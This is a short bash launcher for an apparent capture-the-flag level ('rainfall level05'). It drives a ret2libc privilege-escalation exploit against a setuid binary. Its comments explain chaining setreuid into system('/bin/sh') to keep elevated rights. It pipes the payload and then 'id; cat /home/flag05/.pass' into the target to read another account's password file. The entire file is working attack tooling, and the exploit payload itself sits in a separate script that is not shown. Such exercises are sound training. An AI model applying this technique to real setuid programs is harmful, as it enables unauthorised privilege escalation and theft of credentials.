#!/bin/bash
# rainfall level05 - wintermute exploit launcher
#
# ret2libc: setreuid(1022,1022) then system("/bin/sh"). setreuid makes
# ruid==euid so dash keeps the privilege when system() spawns it. We feed the
# flag-reading command into the spawned shell and keep stdin open via the pipe.
#     sh launch.sh

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
EXPLOIT_PATH="${SCRIPT_DIR}/exploit.py"
TARGET="/home/level05/wintermute"
FLAG_PATH="/home/flag05/.pass"

(python3 "${EXPLOIT_PATH}"; echo "id; cat ${FLAG_PATH}; echo '=== DONE ==='") | "${TARGET}"
